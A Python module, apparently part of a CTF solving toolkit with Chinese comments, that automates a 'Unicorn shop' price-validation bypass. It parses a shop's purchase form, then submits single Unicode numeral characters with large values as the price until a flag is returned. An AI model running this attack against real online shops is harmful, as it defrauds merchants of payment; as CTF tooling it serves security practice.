"""商城价格单字符校验绕过（Unicorn shop 类）。

原理：后端只校验"价格是 1 个字符"，再用 float / unicodedata.numeric / int 解析。
Unicode 里有单字符表示成百上千的数字（罗马数字、亚该亚数字等），一眼看是 1 个字符、
数值却远超商品价。

流程：解析表单与商品表 -> 原价试探 -> 单字符 Unicode 数字从大到小逐个试 -> 命中即停。
"""
from __future__ import annotations

import re
import unicodedata

from .util import Budget, Run, hit, say, step, trim, warn
from .web import Session

# 单字符但数值很大的候选（按数值从大到小排）
BIG_CHARS = [
    "\u2188",  # ↈ  100000
    "\u2182",  # ↂ  10000
    "\u137c",  # ፼  10000
    "\U00010133",  # 𐄳 10000
    "\u2181",  # ↁ  5000
    "\u2180",  # ↀ  1000
    "\u216f",  # Ⅿ  1000
    "\u216e",  # Ⅾ  500
    "\u216d",  # Ⅽ  100
    "\u216c",  # Ⅼ  50
    "\u216b",  # Ⅻ  12
    "\u216a",  # Ⅺ  11
    "\u2169",  # Ⅹ  10
    "\u0669",  # ٩  9（阿拉伯-印度数字）
    "\uff19",  # ９ 全角 9
    "\u2079",  # ⁹ 上标 9
    "\u00bd",  # ½  0.5
]
PRICE_ERR = re.compile(r"only one char|char\(\?\)|单个字符|只能一个|one char", re.I)
MONEY_ERR = re.compile(r"not enough|enough money|余额|不够|insufficient", re.I)
OK_PAT = re.compile(r"success|购买成功|congrat|flag\{|CTF", re.I)


class Shop:
    def __init__(self, url: str, budget: float = 120, out: Run | None = None, sess: Session | None = None):
        self.url = url
        self.bud = Budget(budget)
        self.run = out or Run("shop")
        self.s = sess or Session(timeout=8)
        self.action = url
        self.f_id = "id"
        self.f_price = "price"
        self.items: list[tuple[str, float]] = []

    def parse(self, html: str) -> None:
        # 页面上可能有多个表单（登录框 + 购物车）。按"像不像购买表单"打分挑，别拿第一个凑数。
        best = None
        for fm in re.findall(r"<form[^>]*>.*?</form>", html, re.S | re.I) or [html]:
            m = re.search(r"<form[^>]*action=['\"]?([^'\" >]+)", fm, re.I)
            act = m.group(1) if m else ""
            nms = re.findall(r"<input[^>]*name=['\"]?([^'\" >]+)", fm, re.I)
            score = 0
            if re.search(r"charge|buy|pay|order|shop|cart|purchase", act, re.I):
                score += 3
            if any(re.search(r"price|money|cost|amount", n, re.I) for n in nms):
                score += 2
            if any(re.search(r"^(id|item|goods|pid)$", n, re.I) for n in nms):
                score += 1
            if best is None or score > best[0]:
                best = (score, act, nms)
        _, act, names = best
        if act:
            if act.startswith("http"):
                self.action = act
            elif act.startswith("/"):
                root = re.match(r"(https?://[^/]+)", self.url)
                self.action = (root.group(1) if root else "") + act
            else:
                self.action = self.url.rsplit("/", 1)[0] + "/" + act
        if names:
            self.f_id = next((n for n in names if re.search(r"id|item|goods|pid", n, re.I)), names[0])
            self.f_price = next((n for n in names if re.search(r"price|money|cost|num", n, re.I)),
                                names[1] if len(names) > 1 else "price")
        # 商品表：<td>id</td><td>价格</td>
        for tid, price in re.findall(r"<td>\s*(\d+)\s*</td>\s*<td>\s*([\d.]+)\s*</td>", html):
            try:
                self.items.append((tid, float(price)))
            except ValueError:
                pass
        # 兜底：行内 <tr> id + 价格
        if not self.items:
            for row in re.findall(r"<tr>(.*?)</tr>", html, re.S | re.I):
                nums = re.findall(r">\s*(\d+(?:\.\d+)?)\s*<", row)
                if len(nums) >= 2:
                    self.items.append((nums[0], float(nums[1])))
        say(f"  表单 {self.action}  字段 {self.f_id}/{self.f_price}  商品 {self.items or '未解析到'}")

    def buy(self, item: str, price: str) -> str:
        r = self.s.post(self.action, data={self.f_id: item, self.f_price: price})
        self.run.harvest(r.text)
        return r.text

    def run_all(self) -> list[str]:
        step(f"商城价格校验 {self.url}")
        page = self.s.get(self.url).text
        self.parse(page)
        if not self.items:
            warn("没解析到商品与价格，先看页面结构")
            self.run.save("page.html", page)
            self.run.report()
            return []

        # 1) 原价试一发，确认正常购买能成功
        tid, price = max(self.items, key=lambda x: x[1])
        body = self.buy(tid, str(int(price)))
        say(f"  原价试购 id={tid} price={int(price)} -> {trim(re.sub('<[^>]+>', ' ', body), 80)}")
        if self.run.flags:
            self.run.report()
            return list(self.run.flags)

        # 2) 单字符 Unicode 数字，从大到小
        step("单字符数值绕过")
        for ch in BIG_CHARS:
            if self.bud.over(2):
                break
            val = None
            try:
                val = unicodedata.numeric(ch)
            except (TypeError, ValueError):
                pass
            body = self.buy(tid, ch)
            plain = re.sub(r"<[^>]+>", " ", body)
            tag = f"U+{ord(ch):04X} {ch!r}"
            if self.run.flags:
                hit(f"购买成功 {tag}（numeric={val}）")
                self.run.save("payload.txt", f"{self.f_id}={tid}&{self.f_price}={urllib_quote(ch)}")
                self.run.report()
                return list(self.run.flags)
            if PRICE_ERR.search(plain):
                say(f"  {tag} -> 仍判多字符")
            elif MONEY_ERR.search(plain):
                say(f"  {tag}（numeric={val}）-> 钱不够")
            elif OK_PAT.search(plain):
                hit(f"疑似成功 {tag}")
                self.run.save("resp.html", body)
            else:
                say(f"  {tag}（numeric={val}）-> {trim(plain, 60)}")

        warn("单字符表试完还没成功：看页面提示语，可能限制的是别的字段")
        self.run.save("page.html", page)
        self.run.report()
        return list(self.run.flags)


def urllib_quote(s: str) -> str:
    import urllib.parse
    return urllib.parse.quote(s)
